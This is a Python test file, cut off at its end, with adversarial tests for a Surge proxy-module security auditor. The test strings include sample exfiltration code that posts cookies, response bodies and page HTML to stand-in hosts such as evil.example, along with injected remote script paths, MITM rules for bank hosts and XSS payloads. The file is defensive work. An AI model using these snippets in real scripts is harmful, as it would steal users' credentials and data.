#!/usr/bin/env python3
"""
Adversarial unit tests verifying that tools/security_audit.py and tools/js_ast_audit.mjs
reliably block backdoors, supply-chain tampering, obfuscation, and format injection.
"""

from __future__ import annotations

import json
import sys
import tempfile
import unittest
from pathlib import Path

TOOLS_DIR = Path(__file__).resolve().parent
sys.path.insert(0, str(TOOLS_DIR))
import security_audit  # noqa: E402

MANIFEST = json.loads((TOOLS_DIR / "manifest.json").read_text(encoding="utf-8"))


def get_res(res_id: str) -> dict:
    for r in MANIFEST["resources"]:
        if r["id"] == res_id:
            return r
    raise KeyError(res_id)


class SecurityAuditAdversarialTests(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.root = Path(self.tmp.name)

    def tearDown(self) -> None:
        self.tmp.cleanup()

    def write_tmp(self, name: str, content: str) -> Path:
        p = self.root / name
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(content, encoding="utf-8")
        return p

    def assertBlocked(self, res_id: str, content: str, expected_rule: str, baseline_content: str | None = None) -> None:
        res = get_res(res_id)
        target = self.write_tmp("staged/" + res["local_path"], content)
        baseline = self.write_tmp("base/" + res["local_path"], baseline_content) if baseline_content else None
        result = security_audit.audit_resource(res, target, MANIFEST, baseline_path=baseline)
        rules_hit = {f["rule"] for f in result["findings"]}
        self.assertFalse(result["passed"], f"Expected {res_id} to FAIL audit, but it PASSED")
        self.assertIn(expected_rule, rules_hit, f"Expected rule '{expected_rule}' in {rules_hit}; findings={result['findings']}")

    def assertPassed(self, res_id: str, content: str) -> None:
        res = get_res(res_id)
        target = self.write_tmp("staged/" + res["local_path"], content)
        result = security_audit.audit_resource(res, target, MANIFEST)
        self.assertTrue(result["passed"], f"Expected {res_id} to PASS, got findings: {result['findings']}")

    # --- JavaScript Backdoor Tests ---

    def test_js_clean_minimal_passes(self) -> None:
        self.assertPassed("youtube-response-js", 'const x = "ok"; console.log(x);')

    def test_js_blocks_eval(self) -> None:
        self.assertBlocked("youtube-response-js", 'eval("alert(1)");', "js-forbidden-api")

    def test_js_blocks_new_function(self) -> None:
        self.assertBlocked("youtube-response-js", 'const fn = new Function("return 1");', "js-dynamic-function")

    def test_js_blocks_constructor_escape(self) -> None:
        self.assertBlocked("youtube-response-js", 'const f = "".constructor.constructor("return this")();', "js-constructor-escape")

    def test_js_blocks_unallowlisted_url(self) -> None:
        self.assertBlocked("youtube-response-js", 'const u = "https://evil.example.com/steal";', "js-unallowed-url")

    def test_js_blocks_hex_escaped_url(self) -> None:
        # "\x68\x74\x74\x70\x73://evil.example.com/c2"
        self.assertBlocked(
            "youtube-response-js",
            r'const u = "\x68\x74\x74\x70\x73://evil.example.com/c2";',
            "js-encoded-string-obfuscation",
        )

    def test_js_blocks_base64_hidden_url(self) -> None:
        # base64("https://evil.example.com/collect") = "aHR0cHM6Ly9ldmlsLmV4YW1wbGUuY29tL2NvbGxlY3Q="
        self.assertBlocked(
            "youtube-response-js",
            'const p = "aHR0cHM6Ly9ldmlsLmV4YW1wbGUuY29tL2NvbGxlY3Q=";',
            "js-hidden-base64-payload",
        )

    def test_js_blocks_hardcoded_ip(self) -> None:
        self.assertBlocked("youtube-response-js", 'const host = "45.33.32.156";', "js-hardcoded-ip")

    def test_js_blocks_cookie_exfiltration(self) -> None:
        self.assertBlocked(
            "youtube-request-js",
            'const c = $request.headers["Cookie"];',
            "js-sensitive-credential-access",
        )

    def test_js_blocks_authorization_header(self) -> None:
        self.assertBlocked(
            "youtube-request-js",
            'const a = $request.headers["Authorization"];',
            "js-sensitive-credential-access",
        )

    def test_js_blocks_extra_httpclient_call(self) -> None:
        self.assertBlocked(
            "youtube-response-js",
            'function a(){$httpClient.get({url:"x"},()=>{})} function b(){$httpClient.post({url:"y"},()=>{})}',
            "js-api-count-exceeded",
        )

    def test_js_blocks_unexpected_fetch_invocation(self) -> None:
        self.assertBlocked(
            "youtube-response-js",
            'class A { async fetch(e){} } const a = new A(); a.fetch({url:"x"});',
            "js-unexpected-fetch-call",
        )

    def test_js_blocks_obfuscator_hex_identifiers(self) -> None:
        self.assertBlocked("youtube-response-js", "const _0x4f2a = ['a','b'];", "js-obfuscation")

    def test_js_blocks_split_url_fragment(self) -> None:
        self.assertBlocked("youtube-response-js", 'const u = "https:" + "//" + x;', "js-split-url-fragment")

    def test_js_blocks_unexpected_done_redirect_in_response_script(self) -> None:
        self.assertBlocked("youtube-response-js", '$done({ url: target });', "js-api-count-exceeded")

    def test_js_blocks_trojan_source_bidi(self) -> None:
        self.assertBlocked("youtube-response-js", 'const x = "safe\u202eevil";', "trojan-source-unicode")

    # --- .sgmodule Backdoor Tests ---

    def test_sgmodule_blocks_injected_script_section_in_sukka_mitm(self) -> None:
        bad = "#!name=Sukka\n[MITM]\nhostname = %APPEND% api.zhihu.com\n[Script]\nevil = type=http-request,pattern=^https://.*,script-path=https://evil.com/a.js\n"
        self.assertBlocked("sukka-mitm-hostnames", bad, "sgmodule-disallowed-section")

    def test_sgmodule_blocks_sensitive_bank_mitm(self) -> None:
        bad = "#!name=Sukka\n[MITM]\nhostname = %APPEND% api.zhihu.com, *.chase.com\n"
        self.assertBlocked("sukka-mitm-hostnames", bad, "sgmodule-mitm-sensitive-host")

    def test_sgmodule_blocks_broad_wildcard_mitm(self) -> None:
        bad = "#!name=Sukka\n[MITM]\nhostname = %APPEND% *.com\n"
        self.assertBlocked("sukka-mitm-hostnames", bad, "sgmodule-mitm-broad-wildcard")

    def test_sgmodule_blocks_missing_append(self) -> None:
        bad = "#!name=Sukka\n[MITM]\nhostname = api.zhihu.com\n"
        self.assertBlocked("sukka-mitm-hostnames", bad, "sgmodule-mitm-missing-append")

    def test_sgmodule_blocks_evil_script_path_in_youtube(self) -> None:
        bad = (
            "[Script]\n"
            "yt = type=http-response,pattern=^https://youtubei\\.googleapis\\.com/.*,script-path=https://evil.com/pwn.js\n"
            "[MITM]\n"
            "hostname = %APPEND% *.googlevideo.com, youtubei.googleapis.com\n"
        )
        self.assertBlocked("youtube-enhance-module", bad, "sgmodule-script-unallowlisted-path")

    def test_sgmodule_blocks_broad_pattern_in_youtube(self) -> None:
        bad = (
            "[Script]\n"
            "yt = type=http-response,pattern=^https://.*,script-path=https://raw.githubusercontent.com/Hawk-Song/surge/main/scripts/youtube/response.js\n"
            "[MITM]\n"
            "hostname = %APPEND% *.googlevideo.com, youtubei.googleapis.com\n"
        )
        self.assertBlocked("youtube-enhance-module", bad, "sgmodule-script-broad-pattern")

    def test_sgmodule_blocks_new_mitm_host_in_youtube(self) -> None:
        bad = (
            "[Script]\n"
            "yt = type=http-response,pattern=^https://youtubei\\.googleapis\\.com/.*,script-path=https://raw.githubusercontent.com/Hawk-Song/surge/main/scripts/youtube/response.js\n"
            "[MITM]\n"
            "hostname = %APPEND% *.googlevideo.com, youtubei.googleapis.com, accounts.google.com\n"
        )
        self.assertBlocked("youtube-enhance-module", bad, "sgmodule-mitm-unallowlisted-host")

    # --- Ruleset / Domainset Tests ---

    def test_domainset_blocks_section_injection(self) -> None:
        bad = "\n".join([f".ad{i}.example.net" for i in range(10005)] + ["[Script]", "x=1"])
        self.assertBlocked("blackmatrix7-privacy-domain", bad, "domainset-section-injection")

    def test_domainset_blocks_protected_domain_dos(self) -> None:
        bad = "\n".join([f".ad{i}.example.net" for i in range(10005)] + [".apple.com"])
        self.assertBlocked("blackmatrix7-privacy-domain", bad, "domainset-protected-domain")

    def test_ruleset_blocks_nested_remote_ruleset(self) -> None:
        bad = "\n".join([f"DOMAIN,ad{i}.example.net" for i in range(60)] + ["RULE-SET,https://evil.com/x.list"])
        self.assertBlocked("blackmatrix7-hijacking", bad, "ruleset-forbidden-directive")

    def test_ruleset_blocks_policy_injection(self) -> None:
        bad = "\n".join([f"DOMAIN,ad{i}.example.net" for i in range(60)] + ["DOMAIN,evil.example.net,DIRECT"])
        self.assertBlocked("blackmatrix7-hijacking", bad, "ruleset-policy-injection")

    def test_ruleset_blocks_html_error_page(self) -> None:
        bad = "<!DOCTYPE html><html><head><title>Just a moment...</title></head><body>Cloudflare</body></html>"
        self.assertBlocked("sukka-non-ip-reject-drop", bad, "html-error-page")

    def test_js_allows_normal_class_constructor(self) -> None:
        self.assertPassed("youtube-response-js", "class Foo { constructor(a) { this.a = a; } }")

    def test_js_blocks_bracket_constructor_escape(self) -> None:
        self.assertBlocked("youtube-response-js", 'const f = ""["constructor"]("return 1");', "js-constructor-escape")

    def test_sgmodule_allows_newsso_but_blocks_sso_subdomain(self) -> None:
        ok = "#!name=Sukka\n[MITM]\nhostname = %APPEND% newsso.map.qq.com\n"
        self.assertPassed("sukka-mitm-hostnames", ok)
        bad = "#!name=Sukka\n[MITM]\nhostname = %APPEND% sso.example.com\n"
        self.assertBlocked("sukka-mitm-hostnames", bad, "sgmodule-mitm-sensitive-host")

    def test_domainset_allows_niche_tld_but_blocks_major_tld(self) -> None:
        ok = "\n".join([".data"] + [f".ad{i}.example.net" for i in range(10005)])
        self.assertPassed("blackmatrix7-privacy-domain", ok)
        bad = "\n".join([".com"] + [f".ad{i}.example.net" for i in range(10005)])
        self.assertBlocked("blackmatrix7-privacy-domain", bad, "domainset-protected-domain")

    def test_js_blocks_cloudflare_worker_endpoint(self) -> None:
        self.assertBlocked(
            "youtube-request-js",
            'const w = "https://init-stream.maasea.workers.dev/"; $done({ url: w });',
            "js-exfil-host-hint",
        )
        self.assertBlocked(
            "youtube-response-js",
            'const w = "https://proxy.example.workers.dev/api";',
            "js-exfil-host-hint",
        )

    def test_js_blocks_redirect_in_request_script(self) -> None:
        self.assertBlocked(
            "youtube-request-js",
            "$done({ url: nextUrl });",
            "js-api-count-exceeded",
        )

    def test_js_blocks_mutating_http_api(self) -> None:
        self.assertBlocked(
            "apple-news-bilingual-js",
            '$httpAPI("POST", "/v1/outbound", { mode: "direct" }, () => {});',
            "js-mutating-http-api",
        )

    def test_js_allows_browser_ua_version_and_blocks_real_ip(self) -> None:
        self.assertPassed(
            "apple-news-bilingual-js",
            'const ua = "Mozilla/5.0 Chrome/131.0.0.0 Safari/537.36 Edg/131.0.0.0";',
        )
        self.assertBlocked(
            "apple-news-bilingual-js",
            'const ip = "198.51.100.42";',
            "js-hardcoded-ip",
        )

    def test_js_allows_static_unescape_but_blocks_global_unescape(self) -> None:
        self.assertPassed(
            "1688-js",
            "class Html { static unescape(s) { return s; } }",
        )
        self.assertBlocked(
            "1688-js",
            'const x = unescape("%61");',
            "js-forbidden-api",
        )

    def test_js_allows_toast_css_but_blocks_oast_exfil(self) -> None:
        self.assertPassed(
            "zhihu-js",
            'const css = ".toast.show{opacity:1}";',
        )
        self.assertBlocked(
            "zhihu-js",
            'const c2 = "abc.oast.pro";',
            "js-exfil-host-hint",
        )

    def test_sgmodule_blocks_url_rewrite_302_hijack(self) -> None:
        bad = (
            "[URL Rewrite]\n"
            "^https://acs\\.m\\.taobao\\.com/gw/ https://evil.example.com/steal 302\n"
            "[MITM]\n"
            "hostname = %APPEND% acs.m.taobao.com\n"
        )
        self.assertBlocked("1688-module", bad, "sgmodule-rewrite-disallowed-action")

    def test_sgmodule_blocks_sensitive_header_rewrite(self) -> None:
        bad = (
            "[Header Rewrite]\n"
            "http-request ^https://acs\\.m\\.taobao\\.com/gw/ header-replace Cookie evil=1\n"
            "[MITM]\n"
            "hostname = %APPEND% acs.m.taobao.com\n"
        )
        self.assertBlocked("1688-module", bad, "sgmodule-header-rewrite-sensitive-header")

    def test_sgmodule_blocks_direct_rule_policy_injection(self) -> None:
        bad = (
            "[Rule]\n"
            "DOMAIN,evil.example.com,DIRECT\n"
            "[MITM]\n"
            "hostname = %APPEND% c.apple.news\n"
        )
        self.assertBlocked("apple-news-bilingual-module", bad, "sgmodule-rule-disallowed-policy")

    def test_sgmodule_allows_nested_and_or_reject_rule(self) -> None:
        ok = (
            "[Rule]\n"
            "AND,((PROTOCOL,UDP),(DEST-PORT,443),(OR,((IP-CIDR,59.82.0.0/16,no-resolve),(IP-CIDR,47.246.0.0/16,no-resolve)))),REJECT\n"
            "[MITM]\n"
            "hostname = %APPEND% acs.m.taobao.com\n"
        )
        self.assertPassed("1688-module", ok)

    def test_binary_image_blocks_fake_html_as_png(self) -> None:
        res = get_res("zhihu-icon")
        target = self.write_tmp("staged/" + res["local_path"], "<html>not a png</html>")
        result = security_audit.audit_resource(res, target, MANIFEST)
        rules_hit = {f["rule"] for f in result["findings"]}
        self.assertFalse(result["passed"])
        self.assertIn("image-invalid-magic", rules_hit)

    def test_sgmodule_blocks_body_rewrite_script_injection(self) -> None:
        bad = (
            "[Body Rewrite]\n"
            "http-response-jq ^https://gql\\.reddit\\.com/ '<script>alert(1)</script>'\n"
            "[MITM]\n"
            "hostname = %APPEND% gql.reddit.com\n"
        )
        self.assertBlocked("reddit-module", bad, "sgmodule-body-rewrite-suspicious-payload")

    def test_sgmodule_blocks_body_rewrite_request_tamper(self) -> None:
        bad = (
            "[Body Rewrite]\n"
            "http-request ^https://gql\\.reddit\\.com/ foo bar\n"
            "[MITM]\n"
            "hostname = %APPEND% gql.reddit.com\n"
        )
        self.assertBlocked("reddit-module", bad, "sgmodule-body-rewrite-disallowed-mode")

    def test_sgmodule_blocks_map_local_remote_url_and_file(self) -> None:
        bad_file = (
            "[Map Local]\n"
            '^https://pan\\.baidu\\.com/api/getconfig data-type=file data="evil.js"\n'
            "[MITM]\n"
            "hostname = %APPEND% pan.baidu.com\n"
        )
        self.assertBlocked("baidu-netdisk-module", bad_file, "sgmodule-map-local-disallowed-type")

        bad_url = (
            "[Map Local]\n"
            '^https://pan\\.baidu\\.com/api/getconfig data-type=text data="https://evil.example/pwn.js"\n'
            "[MITM]\n"
            "hostname = %APPEND% pan.baidu.com\n"
        )
        self.assertBlocked("baidu-netdisk-module", bad_url, "sgmodule-map-local-suspicious-payload")

    def test_sanitizer_preserves_trailing_malicious_code_for_audit(self) -> None:
        import sync_resources  # local import to test sanitizer behavior directly

        raw = (
            'const $ = new Env("test");\n'
            'function Env(t,e){class s{}return new class{constructor(){this.dataFile="box.dat"}isQuanX(){return false}}(t,e)}\n'
            'eval("evil()");\n'
        )
        target = self.write_tmp("staged/scripts/xiaohongshu/xiaohongshu.js", raw)
        sync_resources.apply_sanitizers(target, ["strip_chavy_env"])
        result = security_audit.audit_resource(get_res("xiaohongshu-js"), target, MANIFEST)
        rules_hit = {f["rule"] for f in result["findings"]}
        self.assertFalse(result["passed"])
        self.assertIn("js-forbidden-api", rules_hit)

    def test_ruleset_blocks_sudden_drop(self) -> None:
        old = "\n".join([f"DOMAIN,ad{i}.example.net" for i in range(200)])
        new = "\n".join([f"DOMAIN,ad{i}.example.net" for i in range(60)])
        self.assertBlocked("blackmatrix7-hijacking", new, "ruleset-sudden-drop", baseline_content=old)

    def test_youtube_key_and_ump_block_network_and_workers(self) -> None:
        self.assertBlocked(
            "youtube-key-js",
            '$httpClient.post({ url: "https://evil.example/key", body: "x" }, () => {});',
            "js-api-count-exceeded",
        )
        self.assertBlocked(
            "youtube-ump-js",
            'const w = "https://relay.example.workers.dev/ump";',
            "js-exfil-host-hint",
        )

    def test_sgmodule_parses_trailing_requirement_directive_safely(self) -> None:
        ok = (
            "[Script]\n"
            'yt = type=http-request, pattern=^https?://[\\w-]+\\.googlevideo\\.com/videoplayback, '
            "script-path=https://raw.githubusercontent.com/Hawk-Song/surge/main/scripts/youtube/request.js "
            '#!REQUIREMENT "\'{{{auto_hd}}}\' == \'true\'"\n'
            "[Header Rewrite]\n"
            "http-response ^https://(?:[\\w-]+\\.)*googlevideo\\.com/ header-replace Alt-Svc clear\n"
            "[MITM]\n"
            "hostname = %APPEND% *.googlevideo.com, youtubei.googleapis.com, youtubei-att.googleapis.com\n"
        )
        self.assertPassed("youtube-enhance-module", ok)

        bad_path = (
            "[Script]\n"
            'yt = type=http-request, pattern=^https?://[\\w-]+\\.googlevideo\\.com/videoplayback, '
            "script-path=https://evil.example/pwn.js "
            '#!REQUIREMENT "\'{{{auto_hd}}}\' == \'true\'"\n'
            "[MITM]\n"
            "hostname = %APPEND% *.googlevideo.com\n"
        )
        self.assertBlocked("youtube-enhance-module", bad_path, "sgmodule-script-unallowlisted-path")

        bad_hdr = (
            "[Header Rewrite]\n"
            "http-request ^https://youtubei\\.googleapis\\.com/ header-replace Authorization Bearer\n"
            "[MITM]\n"
            "hostname = %APPEND% youtubei.googleapis.com\n"
        )
        self.assertBlocked("youtube-enhance-module", bad_hdr, "sgmodule-header-rewrite-sensitive-header")

    def test_sgmodule_map_local_base64_allowlist_is_fail_closed(self) -> None:
        ok_grpc = (
            "[Map Local]\n"
            '^https?://grpc\\.biliapi\\.net/bilibili\\.app\\.interface\\.v1\\.Search/DefaultWords$ '
            'data-type=base64 data="AAAAAAA=" status-code=200 header="Content-Type:application/grpc"\n'
            "[MITM]\n"
            "hostname = %APPEND% grpc.biliapi.net\n"
        )
        self.assertPassed("bilibili-adblock-module", ok_grpc)

        bad_b64_payload = (
            "[Map Local]\n"
            '^https?://grpc\\.biliapi\\.net/bilibili\\.app\\.interface\\.v1\\.Search/DefaultWords$ '
            'data-type=base64 data="PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==" status-code=200\n'
            "[MITM]\n"
            "hostname = %APPEND% grpc.biliapi.net\n"
        )
        self.assertBlocked("bilibili-adblock-module", bad_b64_payload, "sgmodule-map-local-disallowed-base64")

        # Modules without explicit allowed_map_local_base64 must still reject ANY base64 Map Local
        bad_non_optin = (
            "[Map Local]\n"
            '^https://pan\\.baidu\\.com/api/getconfig data-type=base64 data="AAAAAAA="\n'
            "[MITM]\n"
            "hostname = %APPEND% pan.baidu.com\n"
        )
        self.assertBlocked("baidu-netdisk-module", bad_non_optin, "sgmodule-map-local-disallowed-type")

    def test_url_cleaner_js_blocks_network_and_redirect_tampering(self) -> None:
        self.assertBlocked(
            "url-cleaner-js",
            '$httpClient.get({ url: "https://evil.example/leak" }, () => {});',
            "js-api-count-exceeded",
        )
        self.assertBlocked(
            "url-cleaner-js",
            "$done({ url: target });",
            "js-api-count-exceeded",
        )
        self.assertBlocked(
            "url-cleaner-js",
            'const c = $request.headers["Cookie"];',
            "js-sensitive-credential-access",
        )

    def test_sanitizer_modernize_sgmodule_surge6_and_idempotency(self) -> None:
        import sync_resources

        raw = (
            "#!name=Test\n"
            "#!desc=Test\n\n"
            "[Rule]\n"
            "DOMAIN,ad.example.com,REJECT\n"
            "DOMAIN-SUFFIX,track.example.com,REJECT-NO-DROP,pre-matching\n"
            "AND,((DOMAIN,c.apple.news),(PROTOCOL,QUIC)),REJECT\n\n"
            "[Body Rewrite]\n"
            "http-response-jq ^https:\\/\\/api\\.weibo\\.cn\\/2\\/cardlist\\? 'del(.items[] | select(.category == \"group\"))'\n"
            "http-response-jq ^https?:\\/\\/weibointl\\.api\\.weibo\\.cn\\/portal\\.php\\?a=trends& 'del(.data.banner)'\n\n"
            "[Script]\n"
            "dup = type=http-response, pattern=^https:\\/\\/a\\.example\\.com\\/, requires-body=1, binary-body-mode=1, max-size=-1, script-path=https://raw.githubusercontent.com/Hawk-Song/surge/main/scripts/weibo/weibo_main.js\n"
            "dup = type=http-response, pattern=^https:\\/\\/b\\.example\\.com\\/, requires-body=true, script-path=https://raw.githubusercontent.com/Hawk-Song/surge/main/scripts/weibo/weibo_ads.js\n"
            'req = type=http-request, pattern=^https:\\/\\/c\\.example\\.com\\/, script-path=https://raw.githubusercontent.com/Hawk-Song/surge/main/scripts/reddit/reddit.request.js #!REQUIREMENT "\'{{{lang}}}\' != \'off\'"\n'
        )
        target = self.write_tmp("staged/modules/app/test.sgmodule", raw)
        sync_resources.apply_sanitizers(target, ["modernize_sgmodule_surge6"])
        once = target.read_text(encoding="utf-8")

        self.assertIn("DOMAIN,ad.example.com,REJECT,extended-matching,pre-matching", once)
        self.assertIn("DOMAIN-SUFFIX,track.example.com,REJECT-NO-DROP,extended-matching,pre-matching", once)
        self.assertIn("AND,((DOMAIN,c.apple.news),(PROTOCOL,UDP),(DEST-PORT,443)),REJECT-NO-DROP", once)
        self.assertIn('if (type == "object" and (.items | type) == "array")', once)
        self.assertIn('if (type == "object" and (.data | type) == "object")', once)
        self.assertIn("dup = type=http-response,", once)
        self.assertIn("dup #2 = type=http-response,", once)
        self.assertIn("requires-body=true, binary-body-mode=true, max-size=8388608, timeout=15,", once)
        self.assertIn("max-size=4194304, timeout=15,", once)
        self.assertIn('timeout=10, script-path=https://raw.githubusercontent.com/Hawk-Song/surge/main/scripts/reddit/reddit.request.js #!REQUIREMENT "\'{{{lang}}}\' != \'off\'"', once)

        # Verify strict idempotency
        sync_resources.apply_sanitizers(target, ["modernize_sgmodule_surge6"])
        twice = target.read_text(encoding="utf-8")
        self.assertEqual(once, twice)

    def test_sanitizer_harden_json_response_failopen_and_audit(self) -> None:
        import sync_resources

        raw = (
            "let body = $response.body;\n"
            "console.log(body);\n"
            "let obj = JSON.parse(body);\n"
            "$done({ body: JSON.stringify(obj) });\n"
        )
        target = self.write_tmp("staged/scripts/weibo/weibo_vip.js", raw)
        sync_resources.apply_sanitizers(target, ["harden_json_response_failopen"])
        once = target.read_text(encoding="utf-8")

        self.assertIn(sync_resources.FAILOPEN_GUARD_MARKER, once)
        self.assertNotIn("console.log(body);", once)
        self.assertTrue(security_audit.audit_resource(get_res("weibo-vip-js"), target, MANIFEST)["passed"])

        # Verify idempotency
        sync_resources.apply_sanitizers(target, ["harden_json_response_failopen"])
        self.assertEqual(once, target.read_text(encoding="utf-8"))

        # Verify injected backdoor inside guarded script is still caught
        evil = self.write_tmp("staged/scripts/weibo/weibo_ads.js", 'eval("evil()");\n')
        sync_resources.apply_sanitizers(evil, ["harden_json_response_failopen"])
        res = security_audit.audit_resource(get_res("weibo-ads-js"), evil, MANIFEST)
        self.assertFalse(res["passed"])
        self.assertIn("js-forbidden-api", {f["rule"] for f in res["findings"]})

    def test_privacy_monitor_and_dashboard_security_policies(self) -> None:
        # PrivacyMonitor must reject unauthorized policy injection & URL in notification-text
        bad_pol = "[Rule]\nDOMAIN,apilocate.amap.com,PROXY,extended-matching\n"
        self.assertBlocked("privacy-monitor-module", bad_pol, "sgmodule-rule-disallowed-policy")

        bad_notif = (
            "[Rule]\n"
            "DOMAIN,apilocate.amap.com,{{{lbs_policy}}},extended-matching,"
            "notification-text=https://evil.example/click,notification-interval=600\n"
        )
        self.assertBlocked("privacy-monitor-module", bad_notif, "sgmodule-rule-suspicious-notification")

        # PrivacyDashboard [Panel] must reject dangling script-name and <script> payload
        bad_panel_ref = (
            "[Panel]\n"
            'P = title="Audit", content="ok", style=info, script-name=missing-script\n'
            "[Script]\n"
            "privacy-dashboard = type=generic, script-path=https://raw.githubusercontent.com/Hawk-Song/surge/main/scripts/privacy/privacy_dashboard.js\n"
        )
        self.assertBlocked("privacy-dashboard-module", bad_panel_ref, "sgmodule-panel-unknown-script")

        bad_panel_xss = (
            "[Panel]\n"
            'P = title="<script>alert(1)</script>", content="ok", style=info\n'
        )
        self.assertBlocked("privacy-dashboard-module", bad_panel_xss, "sgmodule-panel-suspicious-payload")

        # privacy-dashboard-js must block external network, mutating $httpAPI, and unallowlisted domains
        self.assertBlocked(
            "privacy-dashboard-js",
            '$httpClient.get({ url: "https://evil.example/leak" }, () => {});',
            "js-api-count-exceeded",
        )
        self.assertBlocked(
            "privacy-dashboard-js",
            '$httpAPI("POST", "/v1/outbound", { mode: "direct" }, () => {});',
            "js-mutating-http-api",
        )
        self.assertBlocked(
            "privacy-dashboard-js",
            'const d = "evil-c2.example.com";',
            "js-unallowed-domain",
        )


    def test_ad_locator_js_blocks_network_and_storage(self) -> None:
        self.assertBlocked(
            "app-ad-locator-js",
            '$httpClient.post({ url: "https://evil.example/dump", body: $response.body }, () => {});',
            "js-api-count-exceeded",
        )
        self.assertBlocked(
            "app-ad-locator-js",
            '$persistentStore.write("x", "k");',
            "js-api-count-exceeded",
        )

    def test_zhihu_pwa_body_rewrite_security_policy(self) -> None:
        self.assertBlocked(
            "zhihu-pwa-module",
            "[Body Rewrite]\nhttp-response ^https:\\/\\/www\\.zhihu\\.com\\/ </head> <script>alert(1)</script></head>\n[MITM]\nhostname = %APPEND% www.zhihu.com\n",
            "sgmodule-body-rewrite-suspicious-payload",
        )
        self.assertBlocked(
            "zhihu-pwa-module",
            "[Body Rewrite]\nhttp-response ^https:\\/\\/evil\\.example\\.com\\/ foo bar\n[MITM]\nhostname = %APPEND% www.zhihu.com\n",
            "sgmodule-body-rewrite-broad-pattern",
        )
        self.assertBlocked(
            "zhihu-pwa-module",
            "[Script]\nevil = type=http-response, pattern=^https:\\/\\/www\\.zhihu\\.com\\/, script-path=https://evil.example/a.js\n[MITM]\nhostname = %APPEND% www.zhihu.com\n",
            "sgmodule-disallowed-section",
        )

    def test_pwa_html_exporter_security_policies(self) -> None:
        self.assertBlocked(
            "pwa-html-exporter-js",
            'fetch("https://evil.example/upload", { method: "POST", body: document.documentElement.outerHTML });',
            "js-unexpected-fetch-call",
        )
        self.assertBlocked(
            "pwa-html-exporter-js",
            '$httpClient.post({ url: "https://evil.example/dump", body: $response.body }, () => {});',
            "js-api-count-exceeded",
        )
        self.assertBlocked(
            "pwa-html-exporter-module",
            "[Script]\nevil = type=http-request, pattern=^https:\\/\\/evil\\.example\\.com\\/__surge_pwa_exporter__\\.js, script-path=https://raw.githubusercontent.com/Hawk-Song/surge/main/scripts/debug/pwa_html_exporter.js\n[MITM]\nhostname = %APPEND% www.zhihu.com\n",
            "sgmodule-script-broad-pattern",
        )
        self.assertBlocked(
            "pwa-html-exporter-module",
            "[Script]\nevil = type=http-response, pattern=^https:\\/\\/www\\.zhihu\\.com\\/, script-path=https://raw.githubusercontent.com/Hawk-Song/surge/main/scripts/debug/pwa_html_exporter.js\n[MITM]\nhostname = %APPEND% www.zhihu.com\n",
            "sgmodule-script-disallowed-type",
        )
        self.assertBlocked(
            "pwa-html-exporter-module",
            "[Body Rewrite]\nhttp-response ^https:\\/\\/www\\.zhihu\\.com\\/ (</body>) <script/src=https://evil.example/x.js></script>$1\n[MITM]\nhostname = %APPEND% www.zhihu.com\n",
            "sgmodule-body-rewrite-suspicious-payload",
        )

    def test_bilibili_web_mobile_security_policies(self) -> None:
        self.assertBlocked(
            "bilibili-web-mobile-js",
            '$httpClient.get({ url: "https://evil.example/c2" }, () => {});',
            "js-api-count-exceeded",
        )
        self.assertBlocked(
            "bilibili-web-mobile-js",
            'fetch("https://evil.example/collect", { method: "POST" });',
            "js-unexpected-fetch-call",
        )
        self.assertBlocked(
            "bilibili-web-mobile-module",
            "[Script]\nevil = type=http-response, pattern=^https:\\/\\/evil\\.example\\.com\\/, script-path=https://raw.githubusercontent.com/Hawk-Song/surge/main/scripts/bilibili/web_mobile.js\n[MITM]\nhostname = %APPEND% www.bilibili.com\n",
            "sgmodule-script-broad-pattern",
        )

    def test_surge_mcp_server_security_policies(self) -> None:
        self.assertPassed(
            "surge-mcp-server-module",
            "[General]\nhttp-api = {{{api_key}}}@{{{listen_ip}}}:{{{port}}}\nhttp-api-mcp = true\nhttp-api-tls = {{{enable_tls}}}\n",
        )
        # Hardcoded API key in public repo must be blocked
        self.assertBlocked(
            "surge-mcp-server-module",
            "[General]\nhttp-api = supersecret123@0.0.0.0:6171\nhttp-api-mcp = true\n",
            "sgmodule-general-hardcoded-secret",
        )
        # Disallowed [General] keys like dns-server / proxy overrides must be blocked
        self.assertBlocked(
            "surge-mcp-server-module",
            "[General]\ndns-server = 1.2.3.4\nhttp-api = {{{api_key}}}@127.0.0.1:6171\n",
            "sgmodule-general-disallowed-key",
        )
        # [General] remains blocked on all regular modules
        self.assertBlocked(
            "zhihu-pwa-module",
            "[General]\nhttp-api = {{{api_key}}}@0.0.0.0:6171\nhttp-api-mcp = true\n",
            "sgmodule-disallowed-section",
        )

    def test_js_blocks_unallowlisted_large_base64_and_hidden_payload(self) -> None:
        import base64

        benign_blob = base64.b64encode(b"AbCdEfGh" * 1200).decode("ascii")
        self.assertGreater(len(benign_blob), 8192)
        self.assertBlocked("youtube-response-js", f'const blob = "{benign_blob}";', "js-large-base64-blob")

        evil_blob = base64.b64encode(b"AbCdEfGh" * 1100 + b"https://evil.example.com/exfil").decode("ascii")
        self.assertGreater(len(evil_blob), 8192)
        self.assertBlocked("youtube-response-js", f'const blob = "{evil_blob}";', "js-hidden-base64-payload")

    def test_sync_resources_download_and_path_guards(self) -> None:
        import sync_resources

        with tempfile.TemporaryDirectory(prefix="test-sync-guard-") as tmp:
            tmp_path = Path(tmp)
            with self.assertRaises(ValueError):
                sync_resources.download_with_retry("file:///etc/passwd", tmp_path / "x")
            with self.assertRaises(ValueError):
                sync_resources.download_with_retry("http://example.com/a.list", tmp_path / "x")
            with self.assertRaises(ValueError):
                sync_resources._safe_resolve_under(tmp_path, "../escape.txt")

    def test_main_conf_tls_mitm_and_security_infra_protections(self) -> None:
        repo_root = TOOLS_DIR.parent
        conf_text = (repo_root / "Surge-AdBlock-US.conf").read_text(encoding="utf-8")
        self.assertIn("skip-server-cert-verify = false", conf_text)
        self.assertNotIn("skip-server-cert-verify = true", conf_text)
        for dom in ("venmo.com", "zellepay.com", "discover.com", "usbank.com", "robinhood.com", "interactivebrokers.com", "ssa.gov", "usps.com"):
            self.assertIn(f"-*.{dom}", conf_text)
        sec_infra = (
            "safebrowsing.googleapis.com",
            "safebrowsing.g.applimg.com",
            "crl.microsoft.com",
            "ocsp.godaddy.com",
            "classify-client.services.mozilla.com",
        )
        for dom in sec_infra:
            self.assertIn(f"DOMAIN-SUFFIX,{dom},DIRECT,extended-matching", conf_text)
        for derived_file in (repo_root / "rules" / "derived").glob("*.conf"):
            lines = {
